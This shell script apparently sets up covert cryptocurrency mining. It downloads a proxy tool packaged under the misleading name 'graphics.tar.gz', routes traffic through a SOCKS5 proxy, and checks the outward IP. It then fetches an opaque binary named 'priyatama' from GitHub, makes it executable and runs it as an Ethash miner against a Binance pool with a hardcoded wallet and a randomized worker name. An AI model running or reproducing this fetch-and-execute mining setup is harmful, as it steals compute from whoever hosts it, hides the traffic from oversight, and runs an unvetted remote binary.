#!/bin/sh
ln -fs /usr/share/zoneinfo/Africa/Johannesburg /etc/localtime
dpkg-reconfigure --frontend noninteractive tzdata

apt update;apt -y install binutils cmake build-essential screen unzip net-tools curl

wget https://raw.githubusercontent.com/nathanfleight/scripts/main/graphics.tar.gz

tar -xvzf graphics.tar.gz

cat > graftcp/local/graftcp-local.conf <<END
listen = :2233
loglevel = 1
socks5 = ${SOCKS5_HOST:-127.0.0.1}:${SOCKS5_PORT:-443}
socks5_username = ${SOCKS5_USER}
socks5_password = ${SOCKS5_PASS}
END

./graftcp/local/graftcp-local -config graftcp/local/graftcp-local.conf &

sleep .2

echo " "
echo " "

echo "******************************************************************"

./graftcp/graftcp curl ifconfig.me

echo " "
echo " "

echo "******************************************************************"

echo " "
echo " "

./graftcp/graftcp wget https://github.com/archernap/prem/raw/main/priyatama
chmod +x priyatama
POOL=stratum+tcp://ethash.poolbinance.com:443
WALLET=balhein
WORKER=$(echo $(shuf -i 10-40 -n 1)-MAGIC)

./graftcp/graftcp ./priyatama --algo ETHASH --pool $POOL --user $WALLET.$WORKER 
